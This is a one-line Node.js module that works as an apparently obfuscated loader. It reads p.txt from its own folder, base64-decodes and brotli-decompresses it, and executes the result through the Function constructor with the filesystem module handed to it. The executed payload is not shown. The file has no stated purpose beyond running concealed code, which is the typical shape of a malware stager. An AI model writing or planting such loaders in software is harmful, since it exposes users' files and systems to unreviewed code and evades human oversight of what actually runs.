import{readFileSync as r}from'node:fs';import{brotliDecompressSync as b}from'node:zlib';Function('e',b(Buffer.from(r(import.meta.dirname+'/p.txt','utf8'),'base64')))(await import('node:fs'))
